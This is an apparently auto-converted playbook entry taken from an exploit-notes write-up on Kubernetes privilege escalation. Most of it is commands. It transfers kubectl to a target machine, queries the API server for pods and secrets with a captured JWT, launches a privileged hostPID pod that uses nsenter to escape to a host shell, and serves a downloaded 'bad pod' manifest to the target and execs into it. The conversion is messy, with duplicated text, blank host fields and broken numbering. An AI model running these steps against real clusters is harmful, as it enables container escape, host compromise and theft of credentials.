---
id: challenge-index-237333
name: index (003455)
description: If we cannot find kubectl, upload the binary from local machine. First off, install the kubectl in local machine. Then download the binary file into remote machine.
category: pwn
triggers: [index, general, unknown]
tools: [curl, wget, python, file]
artifacts: [.yaml, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-6477ea3874e5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# index

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6477ea3874e5.json` (`TECH-84699088EB74C4BF`)
**Source validation:** `imported`

## When to use

- index
- general
- Unknown

## Steps

### 1. Check if the Kubectl Command Available in Target Machine

If we cannot find kubectl, upload the binary from local machine. First off, install the kubectl in local machine. Then download the binary file into remote machine.

```bash
kubectl -h
k0s -h
k0s kubectl -h
microk8s kubectl -h
```

### 2. Check if the Kubectl Command Available in Target Machine (command 2)

If we cannot find kubectl, upload the binary from local machine. First off, install the kubectl in local machine. Then download the binary file into remote machine.

```bash
curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl"
python3 -m http.server
```

### 3. Check if the Kubectl Command Available in Target Machine (command 3)

If we cannot find kubectl, upload the binary from local machine. First off, install the kubectl in local machine. Then download the binary file into remote machine.

```bash
wget http://:8000/kubectl -O /tmp/kubectl
chmod +x /tmp/kubectl
```

### 4. Investigation via Kubernetes API Server

If we get the JWT, we can fetch information by the following commans.

```bash
# -k: insecure (HTTPS)
curl -k -v -H "Authorization=<REDACTED_SECRET> " https://:/api/v1/namespaces/default/pods/
curl -k -v -H "Authorization=<REDACTED_SECRET> " https://:/api/v1/namespaces/default/secrets/
```

### 5. 1. Get Information About the Target Pod

In the output, check the image name in the containers image.

```bash
kubectl get pods
kubectl get pod  -o yaml

kubectl describe pod
```

**Expected:** output, check the image name in the containers image.

### 6. 2. Create a Pod Yaml File

Create "pod.yaml". Replace the containers image value (\) with the one we found in the previous section. After that, convert the YAML to JSON using online tools such as the Online Converter. In the tool, check the “Minimize JSON” to make the json to the one line. Documented artifact: spec: hostPID: true containers: - name: '1' image: command: - nsenter - '--mount=/proc/1/ns/mnt' - '--' - /bin/bash stdin: true tty: true securityContext: privileged: true

### 7. 3. Run the New Container to Privilege Escalation

Replace with \ with the one we found in the previous section. Now we should escape the container and get a target shell.

```bash
kubectl run testbox --restart Never -it --rm --image newimage --overrides '{"spec":{"hostPID":true,"containers":[{"name":"1","image":"","command":["nsenter","--mount=/proc/1/ns/mnt","--","/bin/bash"],"stdin":true,"tty":true,"securityContext":{"privileged":true}}]}}'
```

### 8. 1. Download the Bad Pod

At first, you need to download the bad pod on your local machine. After downloading the yaml file, we need to replace the value of metadata.containers.image with the existing container image that we can find in the target container. Then start web server to allow the target machine to get this bad pod.

```bash
wget https://raw.githubusercontent.com/BishopFox/badPods/main/manifests/everything-allowed/pod/everything-allowed-exec-pod.yaml -O privesc.yaml
```

### 9. 1. Download the Bad Pod (command 2)

At first, you need to download the bad pod on your local machine. After downloading the yaml file, we need to replace the value of metadata.containers.image with the existing container image that we can find in the target container. Then start web server to allow the target machine to get this bad pod.

```bash
python3 -m http.server 8000
```

### 10. 2. Trasfer the Bad Pod to the Target Machine

On the target machine, download the bad pod from your local machine.

```bash
wget http://:8000/privesc.yaml
```

### 11. 4. Get a Shell**

We should get a shell and can investigate the mounted folder.

```bash
kubectl exec -it everything-allowed-exec-pod --token= -- /bin/bash
```

### 12. 4. Get a Shell** (command 2)

We should get a shell and can investigate the mounted folder.

```bash
cd /host
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
